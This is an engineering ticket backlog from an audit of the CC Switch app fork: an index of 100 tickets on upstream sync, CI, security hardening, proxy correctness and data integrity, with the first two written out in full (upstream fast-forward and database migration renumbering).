# CC Switch — next-phase tickets (100)

Generated 2026-12-13 from the audit described in [README.md](README.md). Machine-readable copies: [tickets.json](tickets.json), [tickets.csv](tickets.csv).

Ticket status as of 2026-12-16 is in the **State** column and on each ticket's "Ticket status" line (`state` and `resolution` in tickets.json and tickets.csv); README section 10 summarizes it. The **PR #1** column and the "Status:" lines are the original audit's branch statuses.

Tracks: **A** Converge: upstream sync and PR #1 landing; **B** Release engineering and CI; **C** Security hardening; **D** Proxy correctness; **E** Live config and local-data integrity; **F** Sync, backup and usage data; **G** Frontend correctness, a11y and i18n; **H** Platform, performance and developer experience.

## Index

| ID | Title | Type | Pri | MS | Track | Sev | Effort | PR #1 | State |
|---|---|---|---|---|---|---|---|---|---|
| [CCS-001](#ccs-001--fast-forward-main-to-upstream-v3203-before-landing-any-pr-1-slice) | Fast-forward main to upstream v3.20.3 before landing any PR #1 slice | improve | P0 | M0 | A | high | S | not-applicable | done |
| [CCS-002](#ccs-002--renumber-pr-1-migrations-after-upstream-v16-v18-and-detect-db-lineage-by-name-in-the-ledger) | Renumber PR #1 migrations after upstream v16-v18 and detect DB lineage by name in the ledger | fix | P0 | M0 | A | critical | XL | present | done |
| [CCS-003](#ccs-003--keep-pr-1-snapshots-off-the-db-v6-sync-path-check-writer-schema-version-before-applying) | Keep PR #1 snapshots off the db-v6 sync path; check writer schema version before applying | fix | P0 | M0 | A | high | S | present | done |
| [CCS-004](#ccs-004--re-land-pr-1-as-40-stacked-slices-of-whole-first-parent-steps-cherry-pick--m-1---no-ff) | Re-land PR #1 as ~40 stacked slices of whole first-parent steps (cherry-pick -m 1, --no-ff) | improve | P0 | M0 | A | high | L | not-applicable | done |
| [CCS-005](#ccs-005--port-upstreams-16-servicesproxyrs-commits-into-pr-1s-split-takeover-modules) | Port upstream's 16 services/proxy.rs commits into PR #1's split takeover modules | fix | P0 | M0 | A | high | XL | present | done |
| [CCS-006](#ccs-006--port-upstream-proxy-fixes-routes-and-official-codex-rules-into-pr-1-pipeline-stages-via-a-port-map) | Port upstream proxy fixes, routes and official-Codex rules into PR #1 pipeline stages via a port map | fix | P0 | M0 | A | high | XL | present | partial |
| [CCS-007](#ccs-007--port-codex-0149-config-only-writes-into-the-codex-adapter-drop-the-preserve-auth-default-flip) | Port Codex 0.149 config-only writes into the Codex adapter; drop the preserve-auth default flip | fix | P0 | M0 | A | high | XL | present | done |
| [CCS-008](#ccs-008--rebuild-the-codex-oauth-auth-stage-on-upstreams-multi-account-manager-send-the-workspace-id) | Rebuild the Codex OAuth auth stage on upstream's multi-account manager; send the workspace id | fix | P0 | M0 | A | high | M | present | done |
| [CCS-009](#ccs-009--gate-each-fork-pre-release-on-an-upgradedowngrademixed-peer-sync-test-matrix) | Gate each fork pre-release on an upgrade/downgrade/mixed-peer sync test matrix | improve | P0 | M0 | A | high | M | present | partial |
| [CCS-010](#ccs-010--isolate-the-keychain-credentialstore-in-settings-tests-red-ubuntu-job-and-run-a-real-secret-service-test-in-ci) | Isolate the keychain CredentialStore in settings tests (red ubuntu job) and run a real Secret Service test in CI | fix | P0 | M0 | B | high | M | present | done |
| [CCS-011](#ccs-011--fix-the-cfg-gated-windowsmacos-clippy-errors-and-add-cross-target-clippy-to-ci) | Fix the cfg-gated Windows/macOS clippy errors and add cross-target clippy to CI | fix | P0 | M0 | B | high | S | present | done |
| [CCS-012](#ccs-012--make-supply-chain-checks-pass-zip-default-features-bzip2-106-musl-override-prod-npm-advisories) | Make supply-chain checks pass: zip default features (bzip2-1.0.6), musl override, prod npm advisories | fix | P0 | M0 | B | high | S | present | done |
| [CCS-013](#ccs-013--point-fork-builds-at-a-fork-owned-updater-feed-catalog-and-signing-key) | Point fork builds at a fork-owned updater feed, catalog and signing key | fix | P0 | M0 | B | high | M | present | done |
| [CCS-014](#ccs-014--stop-resolving-local-env-secrets-for-deep-link-supplied-grok-build-configs-port-upstream-5811) | Stop resolving local env secrets for deep-link-supplied Grok Build configs (port upstream #5811) | fix | P0 | M0 | C | high | S | present | done |
| [CCS-015](#ccs-015--accept-container-host-aliases-hostdockerinternal-etc-from-local-peers-in-the-proxy-guard) | Accept container host aliases (host.docker.internal etc.) from local peers in the proxy guard | fix | P0 | M0 | C | high | XS | present | done |
| [CCS-016](#ccs-016--build-a-duplicate-fix-ledger-and-drop-pr-1-commits-that-upstream-v318-v3203-superseded) | Build a duplicate-fix ledger and drop PR #1 commits that upstream v3.18-v3.20.3 superseded | refactor | P1 | M0 | A | medium | M | not-applicable | done |
| [CCS-017](#ccs-017--re-run-pr-1s-file-splits-miscrs-librs-providerform-apptsx-on-upstreams-current-sources) | Re-run PR #1's file splits (misc.rs, lib.rs, ProviderForm, App.tsx) on upstream's current sources | refactor | P1 | M0 | A | high | XL | present | done |
| [CCS-018](#ccs-018--fix-clean-merge-breakages-useautocompact-import-revived-dead-code-modifydelete-files) | Fix clean-merge breakages: useAutoCompact import, revived dead code, modify/delete files | fix | P1 | M0 | A | medium | S | present | done |
| [CCS-019](#ccs-019--re-apply-upstream-converter-fixes-inside-the-ir-codecs-and-pin-one-toolresult-encoding-with-goldens) | Re-apply upstream converter fixes inside the IR codecs and pin one tool_result encoding with goldens | fix | P1 | M0 | A | high | XL | present | partial |
| [CCS-020](#ccs-020--re-home-upstream-xai-grok-oauth-support-in-pipeline-auth-transport-and-endpoint-stages) | Re-home upstream xAI Grok OAuth support in pipeline auth, transport and endpoint stages | fix | P1 | M0 | A | high | L | present | done |
| [CCS-021](#ccs-021--integrate-upstreams-pi-app-through-pr-1s-adapter-form-preset-and-ingest-registries) | Integrate upstream's Pi app through PR #1's adapter, form, preset and ingest registries | fix | P1 | M0 | A | medium | L | present | done |
| [CCS-022](#ccs-022--adopt-upstreams-session-importers-behind-one-usage-writer-read-pool-and-byte-cursor) | Adopt upstream's session importers behind one usage writer, read pool and byte cursor | refactor | P1 | M0 | A | medium | L | present | done |
| [CCS-023](#ccs-023--harvest-trusting-cray-map-its-unique-fixes-onto-slices-record-behaviour-decisions-then-archive-it) | Harvest trusting-cray: map its unique fixes onto slices, record behaviour decisions, then archive it | improve | P1 | M0 | A | medium | L | not-applicable | partial |
| [CCS-024](#ccs-024--ship-release-notes-and-rollback-paths-for-every-user-visible-default-pr-1-changes) | Ship release notes and rollback paths for every user-visible default PR #1 changes | improve | P1 | M0 | A | medium | S | present | done |
| [CCS-025](#ccs-025--fix-the-flatpak-build-libdbusmenu-typelib-eol-gnome-48-and-allow-secret-service-access) | Fix the Flatpak build (libdbusmenu typelib, EOL GNOME 48) and allow Secret Service access | fix | P1 | M0 | B | medium | M | present | partial |
| [CCS-026](#ccs-026--establish-a-codeql-baseline-config--paths-ignore-dismiss-triaged-fps-make-it-a-required-check) | Establish a CodeQL baseline: config + paths-ignore, dismiss triaged FPs, make it a required check | improve | P1 | M0 | B | medium | M | present | partial |
| [CCS-027](#ccs-027--releasenightly-workflows-trigger-r2-sync-fix-asset-names-tag-concurrency-nightly-s3-guard-smoke-visibility) | Release/nightly workflows: trigger R2 sync, fix asset names, tag concurrency, nightly S3 guard, smoke visibility | fix | P1 | M0 | B | high | L | not-applicable | partial |
| [CCS-028](#ccs-028--fix-mains-baseline-root-safe-export-test-poisoned-test-mutex-node-22-in-ci-missing-locale-keys) | Fix main's baseline: root-safe export test, poisoned test mutex, Node 22 in CI, missing locale keys | fix | P1 | M0 | B | medium | L | partial | done |
| [CCS-029](#ccs-029--keep-one-proxy-guard-when-merging-cray-pr-1-accessguard-plus-crays-token-features) | Keep one proxy guard when merging cray: PR #1 access_guard plus cray's token features | refactor | P1 | M0 | C | high | M | present | done |
| [CCS-030](#ccs-030--purge-the-context7-key-from-pr-1-roadmap-docs-and-confirm-revocation) | Purge the Context7 key from PR #1 roadmap docs and confirm revocation | fix | P1 | M0 | C | low | XS | partial | partial |
| [CCS-031](#ccs-031--map-upstreams-pricing-commits-and-modelsdev-sync-onto-pr-1s-pricing-data-model) | Map upstream's pricing commits and models.dev sync onto PR #1's pricing data model | fix | P2 | M0 | A | medium | M | present | partial |
| [CCS-032](#ccs-032--run-backend-ci-in-parallel-with-frontend-and-report-all-linttest-failures-no-fail-fast) | Run backend CI in parallel with frontend and report all lint/test failures (no fail-fast) | improve | P2 | M0 | B | medium | M | present | done |
| [CCS-033](#ccs-033--bind-vault-placeholders-to-their-owning-provider-and-reject-foreign-refs-on-import) | Bind vault placeholders to their owning provider and reject foreign refs on import | fix | P0 | M1 | C | high | M | present | done |
| [CCS-034](#ccs-034--make-share-bundle-import-inert-disable-mcp-show-commandshosts-stop-key-carry-over) | Make share-bundle import inert: disable MCP, show commands/hosts, stop key carry-over | fix | P0 | M1 | C | high | M | present | done |
| [CCS-035](#ccs-035--close-exportshare-redaction-gaps-camelcase-keys-key-pool-usage-creds-mcp-argsurls) | Close export/share redaction gaps: camelCase keys, key pool, usage creds, MCP args/URLs | fix | P1 | M1 | C | high | M | present | partial |
| [CCS-036](#ccs-036--refuse-plaintext-and-replayed-sync-snapshots-when-e2e-encryption-is-on-mac-the-manifest) | Refuse plaintext and replayed sync snapshots when E2E encryption is on; MAC the manifest | fix | P1 | M1 | C | high | M | present | done |
| [CCS-037](#ccs-037--route-every-live-config-writer-takeover-hermes-openclaw-authjson-through-one-guarded-gate) | Route every live-config writer (takeover, Hermes, OpenClaw, auth.json) through one guarded gate | fix | P1 | M1 | C | high | L | present | done |
| [CCS-038](#ccs-038--store-copilot-github-and-codex-oauth-refresh-tokens-via-secretbackend-prov-10) | Store Copilot GitHub and Codex OAuth refresh tokens via SecretBackend (PROV-10) | fix | P1 | M1 | C | medium | M | present | done |
| [CCS-039](#ccs-039--keep-proxylivebackup-credentials-in-the-vault-and-purge-plaintext-from-free-pagesbackups) | Keep proxy_live_backup credentials in the vault and purge plaintext from free pages/backups | fix | P1 | M1 | C | medium | M | present | done |
| [CCS-040](#ccs-040--strip-upstream-urlsuserinfo-from-transport-errors-bound-and-redact-lasterror-on-apistatus) | Strip upstream URLs/userinfo from transport errors; bound and redact last_error on /api/status | fix | P1 | M1 | C | medium | M | present | done |
| [CCS-041](#ccs-041--match-copilot-balance-and-coding-plan-vendors-by-parsed-host-not-substring) | Match Copilot, balance and coding-plan vendors by parsed host, not substring | fix | P1 | M1 | C | high | M | present | partial |
| [CCS-042](#ccs-042--stop-logging-mcp-auth-headers-introduce-secretstring-with-redacting-debug-and-centralize-log-redaction) | Stop logging MCP auth headers; introduce SecretString with redacting Debug and centralize log redaction | refactor | P1 | M1 | C | high | L | partial | done |
| [CCS-043](#ccs-043--delete-launcher-key-filesscripts-reliably-and-use-unique-per-launch-names) | Delete launcher key files/scripts reliably and use unique per-launch names | fix | P1 | M1 | C | medium | M | partial | done |
| [CCS-044](#ccs-044--deep-link-review-decode-previews-with-the-import-decoder-show-stored-specs-flag-risky-env-keys) | Deep-link review: decode previews with the import decoder, show stored specs, flag risky env keys | fix | P1 | M1 | C | high | M | partial | done |
| [CCS-045](#ccs-045--add-a-weekly-upstream-drift-report-merge-tree-and-an-upstream-first-policy) | Add a weekly upstream drift report (merge-tree) and an upstream-first policy | improve | P2 | M1 | A | medium | S | not-applicable | done |
| [CCS-046](#ccs-046--harden-the-vault-per-db-namespace-windows-2560-byte-limit-no-memory-backend-in-release-resolve-outside-the-db-mutex) | Harden the vault: per-DB namespace, Windows 2,560-byte limit, no memory backend in release, resolve outside the DB mutex | fix | P2 | M1 | C | medium | L | present | done |
| [CCS-047](#ccs-047--make-managed-policy-admin-first-and-fail-closed-enforce-it-on-switch-backfill-and-import) | Make managed policy admin-first and fail-closed; enforce it on switch, backfill and import | fix | P2 | M1 | C | medium | M | present | done |
| [CCS-048](#ccs-048--proxy-token-lifecycle-regenerate-with-hot-swap-scrub-after-validation-opt-in-loopback-auth-per-app-route-enforcement) | Proxy token lifecycle: regenerate with hot swap, scrub after validation, opt-in loopback auth, per-app route enforcement | improve | P2 | M1 | C | medium | L | present | partial |
| [CCS-049](#ccs-049--strip-cookie-x-forwarded-forx-real-ip-and-chatgpt-identity-headers-before-forwarding) | Strip Cookie, X-Forwarded-For/X-Real-IP and ChatGPT identity headers before forwarding | fix | P2 | M1 | C | low | S | present | done |
| [CCS-050](#ccs-050--keep-project-binding-backups-that-contain-api-keys-out-of-git-and-bound-their-count) | Keep project-binding backups that contain API keys out of git and bound their count | fix | P2 | M1 | C | medium | S | not-checked | done |
| [CCS-051](#ccs-051--mask-secrets-in-the-live-write-diff-preview-and-universal-provider-preview) | Mask secrets in the live-write diff preview and universal-provider preview | improve | P2 | M1 | C | medium | S | present | done |
| [CCS-052](#ccs-052--preserve-cli-live-config-edits-made-during-proxy-takeover-on-restore-and-hot-switch) | Preserve CLI live-config edits made during proxy takeover on restore and hot switch | fix | P1 | M2 | D | high | L | present | done |
| [CCS-053](#ccs-053--serialize-proxy-lifecycle-and-per-app-takeover-teardown-with-one-lock-startstop-profile-apply) | Serialize proxy lifecycle and per-app takeover teardown with one lock (start/stop, profile apply) | fix | P1 | M2 | D | medium | L | present | done |
| [CCS-054](#ccs-054--make-the-raw-anthropic-transport-honor-systemenv-proxies-and-proxy-credentials) | Make the raw Anthropic transport honor system/env proxies and proxy credentials | fix | P1 | M2 | D | high | M | present | done |
| [CCS-055](#ccs-055--handle-the-final-unterminated-sse-event-in-converters-and-usage-collection-unify-sse-parsing) | Handle the final unterminated SSE event in converters and usage collection; unify SSE parsing | fix | P1 | M2 | D | medium | L | present | done |
| [CCS-056](#ccs-056--make-chat-stream-converters-tolerant-null-error-placeholders-reasoning-forms-refusallegacy-deltas) | Make Chat stream converters tolerant: null error placeholders, reasoning forms, refusal/legacy deltas | fix | P1 | M2 | D | high | XL | present | done |
| [CCS-057](#ccs-057--fix-codex-tool-history-conversion-content-arrays-orphan-outputs-malformed-arguments) | Fix Codex tool-history conversion: content arrays, orphan outputs, malformed arguments | fix | P1 | M2 | D | high | L | present | partial |
| [CCS-058](#ccs-058--fix-gemini-shadow-replay-overwriting-turns-and-send-enum-tool-schemas-via-parametersjsonschema) | Fix Gemini shadow replay overwriting turns and send enum tool schemas via parametersJsonSchema | fix | P1 | M2 | D | high | M | present | done |
| [CCS-059](#ccs-059--extend-proxy-e2e-to-codexgemini-managed-auth-timeouts-and-takeover-lifecycle-run-in-ci) | Extend proxy e2e to Codex/Gemini, managed auth, timeouts and takeover lifecycle; run in CI | improve | P1 | M2 | D | medium | XL | present | partial |
| [CCS-060](#ccs-060--unify-file-writes-in-one-fsutil-windows-safe-atomic-rename-fsync-symlink-preservation) | Unify file writes in one fs_util: Windows-safe atomic rename, fsync, symlink preservation | fix | P1 | M2 | E | medium | L | partial | done |
| [CCS-061](#ccs-061--make-settingsjson-tolerant-of-unknown-values-and-stop-overlapping-full-object-saves-reverting-fields) | Make settings.json tolerant of unknown values and stop overlapping full-object saves reverting fields | fix | P1 | M2 | E | medium | M | not-checked | done |
| [CCS-062](#ccs-062--harden-codex-journal-recovery-locked-path-only-check-current-content-cover-catalogauth) | Harden Codex journal recovery: locked path only, check current content, cover catalog/auth | fix | P1 | M2 | E | medium | S | present | done |
| [CCS-063](#ccs-063--stop-common-config-extraction-leaking-keyscredentials-into-shared-and-synced-snippets) | Stop common-config extraction leaking keys/credentials into shared and synced snippets | fix | P1 | M2 | E | medium | S | present | done |
| [CCS-064](#ccs-064--check-ownership-before-deleting-or-replacing-same-named-skill-directories) | Check ownership before deleting or replacing same-named skill directories | fix | P1 | M2 | E | high | M | present | done |
| [CCS-065](#ccs-065--backfill-external-claudemdagentsmd-edits-before-editing-or-disabling-a-prompt) | Backfill external CLAUDE.md/AGENTS.md edits before editing or disabling a prompt | fix | P1 | M2 | E | high | S | present | done |
| [CCS-066](#ccs-066--make-ccs-and-the-gui-coexist-no-crash-recovery-under-a-headless-lock-read-only-db-opens) | Make ccs and the GUI coexist: no crash recovery under a headless lock, read-only DB opens | fix | P1 | M2 | E | high | M | present | done |
| [CCS-067](#ccs-067--make-sync-uploads-atomic-content-addressed-artifacts-manifest-cas-and-retry-failed-auto-uploads) | Make sync uploads atomic (content-addressed artifacts, manifest CAS) and retry failed auto-uploads | fix | P1 | M2 | F | medium | L | present | done |
| [CCS-068](#ccs-068--preserve-device-local-tables-and-takeover-state-on-sql-import-and-restore) | Preserve device-local tables and takeover state on SQL import and restore | fix | P1 | M2 | F | high | M | present | partial |
| [CCS-069](#ccs-069--stop-usage-double-counting-pruned-history-re-imports-reused-ids-partial-lines) | Stop usage double counting: pruned-history re-imports, reused ids, partial lines | fix | P1 | M2 | F | high | M | present | done |
| [CCS-070](#ccs-070--serialize-optimistic-provider-switches-route-undo-through-guards-refresh-on-backend-events) | Serialize optimistic provider switches, route Undo through guards, refresh on backend events | fix | P1 | M2 | G | medium | M | present | done |
| [CCS-071](#ccs-071--move-the-remaining-synchronous-features-and-sync-commands-off-the-ui-thread-and-enforce-it-in-architecture-tests) | Move the remaining synchronous features/* and sync commands off the UI thread and enforce it in architecture tests | improve | P1 | M2 | H | medium | S | not-checked | done |
| [CCS-072](#ccs-072--commit-stoprestore-and-crash-recovery-per-app-keep-takeover-intent-and-notify-on-failure) | Commit stop/restore and crash recovery per app; keep takeover intent and notify on failure | fix | P2 | M2 | D | medium | S | present | done |
| [CCS-073](#ccs-073--measure-stream-first-byteidle-timeouts-on-upstream-bytes-not-converter-output) | Measure stream first-byte/idle timeouts on upstream bytes, not converter output | fix | P2 | M2 | D | medium | S | present | done |
| [CCS-074](#ccs-074--map-anthropic-server-tools-and-responses-textformat-correctly-across-bridges) | Map Anthropic server tools and Responses text.format correctly across bridges | fix | P2 | M2 | D | medium | S | present | done |
| [CCS-075](#ccs-075--count-mid-stream-failures-as-failures-ignore-stale-half-open-probe-outcomes) | Count mid-stream failures as failures; ignore stale half-open probe outcomes | fix | P2 | M2 | D | medium | M | present | done |
| [CCS-076](#ccs-076--fix-failover-and-routing-stale-switches-hysteresis-gemini-model-rules-failover-tail-round-robin-least-latency) | Fix failover and routing: stale switches, hysteresis, Gemini model rules, failover tail, round-robin, least-latency | fix | P2 | M2 | D | medium | L | present | done |
| [CCS-077](#ccs-077--oauth-control-plane-read-locks-during-polling-timeouts-single-flight-refresh-401-invalidation) | OAuth control plane: read locks during polling, timeouts, single-flight refresh, 401 invalidation | fix | P2 | M2 | D | medium | L | present | done |
| [CCS-078](#ccs-078--forward-upstream-rate-limit-headers-and-render-errors-in-the-clients-protocol) | Forward upstream rate-limit headers and render errors in the client's protocol | improve | P2 | M2 | D | medium | M | present | done |
| [CCS-079](#ccs-079--stop-gemini-backfill-resurrecting-mcpservers-and-preserve-settingsjson-comments) | Stop Gemini backfill resurrecting mcpServers and preserve settings.json comments | fix | P2 | M2 | E | medium | S | present | done |
| [CCS-080](#ccs-080--mcp-lifecycle-remove-from-every-app-before-deleting-the-row-respect-enabledfalse) | MCP lifecycle: remove from every app before deleting the row; respect enabled:false | fix | P2 | M2 | E | medium | M | partial | partial |
| [CCS-081](#ccs-081--opencode-read-only-omo-import-back-up-hand-edited-jsonc-honour-opencodeconfig-and-opencodejsonc) | OpenCode: read-only OMO import, back up hand-edited .jsonc, honour OPENCODE_CONFIG and opencode.jsonc | fix | P2 | M2 | E | medium | L | partial | partial |
| [CCS-082](#ccs-082--make-providermeta-forward-compatible-and-validate-opencodeopenclaw-structure-at-save) | Make ProviderMeta forward-compatible and validate OpenCode/OpenClaw structure at save | fix | P2 | M2 | E | medium | M | partial | done |
| [CCS-083](#ccs-083--fix-s3-key-encoding-and-chinafipsdualstack-endpoints) | Fix S3 key encoding and China/FIPS/dualstack endpoints | fix | P2 | M2 | F | medium | S | present | done |
| [CCS-084](#ccs-084--finish-db-20-tombstones-or-remove-them-derive-auto-sync-triggers-from-syncsyncedtables) | Finish DB-20 tombstones or remove them; derive auto-sync triggers from SYNC_SYNCED_TABLES | fix | P2 | M2 | F | low | XL | present | partial |
| [CCS-085](#ccs-085--make-the-claude-common-config-editor-a-draft-fix-endpointspeedtest-and-preset-reset-bugs) | Make the Claude common-config editor a draft; fix EndpointSpeedTest and preset reset bugs | fix | P2 | M2 | G | high | M | present | done |
| [CCS-086](#ccs-086--add-i18n-parity-ci-keys-placeholders-plurals-and-prune-orphan-locale-keys) | Add i18n parity CI (keys, placeholders, plurals) and prune orphan locale keys | improve | P2 | M2 | G | medium | M | partial | done |
| [CCS-087](#ccs-087--fix-broken-provider-presets-and-add-table-driven-preset-invariant-tests) | Fix broken provider presets and add table-driven preset invariant tests | fix | P2 | M2 | G | medium | L | present | done |
| [CCS-088](#ccs-088--test-optimistic-mutations-and-proxy-panels-against-a-real-queryclient--msw) | Test optimistic mutations and proxy panels against a real QueryClient + MSW | improve | P2 | M2 | G | medium | M | present | done |
| [CCS-089](#ccs-089--introduce-a-structured-ipc-error-contract-and-translate-backend-errors-in-all-four-locales) | Introduce a structured IPC error contract and translate backend errors in all four locales | refactor | P1 | M3 | G | high | XL | partial | partial |
| [CCS-090](#ccs-090--stream-sync-artifacts-to-temp-files-instead-of-holding-up-to-2x512-mb-in-memory-svc-36) | Stream sync artifacts to temp files instead of holding up to 2x512 MB in memory (SVC-36) | improve | P2 | M3 | F | medium | L | present | partial |
| [CCS-091](#ccs-091--accessibility-pass-focus-containment-in-panels-virtualized-list-focus-combobox-labels) | Accessibility pass: focus containment in panels, virtualized list focus, combobox, labels | improve | P2 | M3 | G | medium | M | partial | done |
| [CCS-092](#ccs-092--take-backupsexports-from-a-wal-read-snapshot-recover-from-mutex-poisoning-move-cost-math-out-of-the-db-lock) | Take backups/exports from a WAL read snapshot, recover from mutex poisoning, move cost math out of the DB lock | improve | P2 | M3 | H | medium | S | not-checked | done |
| [CCS-093](#ccs-093--cache-per-app-proxy-runtime-config-and-current-provider-cut-per-request-clones) | Cache per-app proxy runtime config and current provider; cut per-request clones | improve | P2 | M3 | H | medium | M | partial | done |
| [CCS-094](#ccs-094--lazy-load-locales-and-first-rundeep-link-dialogs-and-enforce-a-startup-bundle-budget) | Lazy-load locales and first-run/deep-link dialogs and enforce a startup bundle budget | improve | P2 | M3 | H | low | S | not-checked | done |
| [CCS-095](#ccs-095--make-crash-reports-actionable-symbols-size-cap-frontend-errorboundary-no-env-leakage) | Make crash reports actionable: symbols, size cap, frontend ErrorBoundary, no env leakage | improve | P2 | M3 | H | medium | L | not-checked | done |
| [CCS-096](#ccs-096--windowslinux-launch-fixes-bat-quoting-appimage-autostart-env-conflict-deletes) | Windows/Linux launch fixes: .bat quoting, AppImage autostart, env-conflict deletes | fix | P2 | M3 | H | medium | M | present | done |
| [CCS-097](#ccs-097--ship-routing-and-key-pool-ui-with-per-key-status-make-rotation-work-for-grok-build) | Ship routing and key-pool UI with per-key status; make rotation work for Grok Build | improve | P3 | M3 | D | medium | L | present | done |
| [CCS-098](#ccs-098--introduce-a-single-vendor-registry-that-generates-per-app-presets-with-stable-ids) | Introduce a single vendor registry that generates per-app presets with stable ids | refactor | P3 | M3 | G | high | XL | present | partial |
| [CCS-099](#ccs-099--generate-the-invoke-handler-from-tauri-specta-and-remove-unused-commands-wrappers-and-dead-code) | Generate the invoke handler from tauri-specta and remove unused commands, wrappers and dead code | refactor | P3 | M3 | H | medium | L | present | partial |
| [CCS-100](#ccs-100--decouple-the-ccs-cli-from-tauriwebkit-as-the-first-step-of-the-crate-split) | Decouple the ccs CLI from Tauri/WebKit as the first step of the crate split | improve | P3 | M3 | H | medium | XL | present | partial |

## M0 Converge (weeks 1-4)

### CCS-001 — Fast-forward main to upstream v3.20.3 before landing any PR #1 slice

`improve` · **P0** · M0 · track A (Converge: upstream sync and PR #1 landing) · severity high · effort S · applies to `integration`

Status: main **present** · PR #1 **not-applicable** · cray not-checked · upstream not-checked

Ticket status (2026-12-16): **done**. Upstream v3.20.3 (+6 later commits, bd247a4) merged first, no-ff, on the integration branch (b9fd51d03); status recorded in README section 9 (S37). Moving main itself is a maintainer merge.

**Problem.** Landing PR #1 first means:
- shipping fork v16-v18 that collide with released upstream migrations;
- one 208-file conflict merge that nobody can review;
- hand-porting upstream's +5.3k-line services/proxy.rs changes into PR #1's split modules;
- re-resolving the same files at every later upstream sync.

**Verification notes.** git merge-base --is-ancestor origin/main d695a2d77 succeeds (fast-forward possible). rev-list counts 303 commits to d695a2d77 and 309 to bd247a4. git merge-tree --write-tree --name-only 9536d08 bd247a4 gives 208 conflicted files (199 content, 7 modify/delete, 2 add/add); against d695a2d77 it gives 207. services/proxy.rs on upstream is +5285/-1743 vs main; PR #1 deleted it in f2fbcb43a, so this is a modify/delete conflict. I did not recount the 756 hunks or the per-wave cumulative numbers. Note that bd247a4 adds 6 unreleased post-v3.20.3 commits (1d5d90f4a..bd247a4ad), so d695a2d77 is the right released target.

**Evidence**

- `src-tauri/src/database/mod.rs:55` @main — main is v3.17.0, schema 15. 613fef7 is the merge-base of main, PR #1, cray and upstream.
- `src-tauri/src/database/mod.rs:56` @upstream — v3.20.3 (d695a2d77) is a fast-forward of main: 303 commits, no conflicts.
- `src-tauri/src/services/proxy.rs:1` @upstream — Upstream grew this file +5,285/-1,743. PR #1 deleted it (modify/delete conflict).

**Proposal.** git push origin d695a2d77:main (fast-forward only; check first with git merge-base --is-ancestor origin/main d695a2d77). Tag it, e.g. sync/upstream-v3.20.3. Run CI on the unchanged tree. Then base every PR #1 slice on the new main. Optionally take bd247a4 instead, but say it includes the unreleased commits #7319/#7318/#7330/#7346/#3369 and 1d5d90f4a.

**Acceptance criteria**

- [ ] main contains d695a2d77 with no merge commit, and CI is green there.
- [ ] Every PR #1 slice PR targets main after the sync.
- [ ] No fork release is cut until the migration ticket is merged.

Sources: I1-02 (verified:confirmed)

### CCS-002 — Renumber PR #1 migrations after upstream v16-v18 and detect DB lineage by name in the ledger

`fix` · **P0** · M0 · track A (Converge: upstream sync and PR #1 landing) · severity critical · effort XL · applies to `integration`

Status: main **not-checked** · PR #1 **present** · cray not-checked · upstream present · depends on CCS-001

Ticket status (2026-12-16): **done**. Upstream v1-v18 unchanged, fork migrations v19-v29 registered by name with probes; fixtures upstream_v3_20_3_database_migrates_to_fork_head and old_fork_database_is_repaired_by_name (S06, S11, S13, S22, S29, S33, S36, S37).

**Problem.** Scenario: a user ran upstream 3.20.1+ (user_version 18), then installs the fork, restores an SQL/.db backup made by that build, or pulls a WebDAV/S3 snapshot from a device running it. PR #1 marks its own v16-v18 as applied and runs only v19-v27. proxy_request_logs then has no dedup_hidden column, so every dashboard query built on effective_usage_log_filter (`l.dedup_hidden = 0`) fails with 'no such column', and the dedup triggers are never created. update_byte_cursor_on and load_byte_cursors fail on every session sync. Because the ledger says these migrations ran, no later start repairs the schema. Upstream DBs at v16 or v17 hit the same gap. The reverse also breaks: an integrated build that simply adopts upstream's numbering would treat fork DBs (v16-v27) as upstream-shaped and skip upstream's Codex usage reset and session_usage_dedup table. Upstream will keep allocating v19+, so the collision will recur.

**Verification notes.** PR #1 schema.rs:43 BASELINE_SCHEMA_VERSION=17; registry v16 request_log_dedup_flag_and_index_trim (:173), v17 migration_ledger_and_startup_repairs (:180), v18 session_log_sync_byte_offsets (:187). Upstream schema.rs:1559 v16 = reset_codex_usage_on_conn, :1565 v17 = CREATE TABLE session_usage_dedup, :1588 v18 = last_byte_offset/last_tail_fingerprint, with SCHEMA_VERSION 18 at database/mod.rs:56. CHANGELOG lines 249 and 167 confirm 3.20.0 v16->v17 and 3.20.1 v17->v18. apply_schema_migrations_on_conn@pr1 (schema.rs:761-787) only rejects version>SCHEMA_VERSION. It backfills ledger rows for every migration <= user_version (782-784), and warn_on_ledger_mismatch (894-913) only logs name/checksum mismatches without checking columns. So an upstream v18 DB opened by PR #1 skips dedup_hidden. create_tables_on_conn uses CREATE TABLE IF NOT EXISTS and the trigger helper skips when the column is missing (schema.rs:2345), so usage_stats.rs:339 queries on dedup_hidden then fail. The reverse direction loses session_usage_dedup and the last_byte_offset columns. The same path runs for SQL import (backup.rs:630-631) and .db restore staging (1659-1660). DB_COMPAT_VERSION is 6 on both lines: upstream sync_protocol.rs:30 hard-codes it, and PR #1 derives it from the registry with no breaks_sync:true migration, so cross-line snapshots are accepted.

**Evidence**

- `src-tauri/src/database/schema.rs:43` @pr1 — BASELINE_SCHEMA_VERSION = 17; registry runs v16..v27
- `src-tauri/src/database/schema.rs:173` @pr1 — PR #1 v16 = request_log_dedup_flag_and_index_trim (proxy_request_logs.dedup_hidden + triggers)
- `src-tauri/src/database/schema.rs:187` @pr1 — PR #1 v18 = session_log_sync byte_offset/prefix_hash
- `src-tauri/src/database/schema.rs:782` @pr1 — backfills ledger rows for every migration <= user_version and runs only later ones; never checks columns
- `src-tauri/src/services/usage_stats.rs:339` @pr1 — effective_usage_log_filter always emits dedup_hidden = 0.
- `src-tauri/src/services/session_usage/ingest.rs:395` @pr1 — Reads byte_offset and prefix_hash with no fallback.
- `src-tauri/src/database/schema.rs:776` @pr1 — prepare_pre_baseline only below v17; ledger backfills every version <= user_version without checking artifacts, then runs only later versions
- `src-tauri/src/database/schema.rs:274` @pr1 — Compile-time check requires versions to start at 1 and be contiguous, so a separate namespace needs a registry change.
- `src-tauri/src/database/mod.rs:56` @upstream — Upstream added three numbered migrations in v3.19-v3.20.

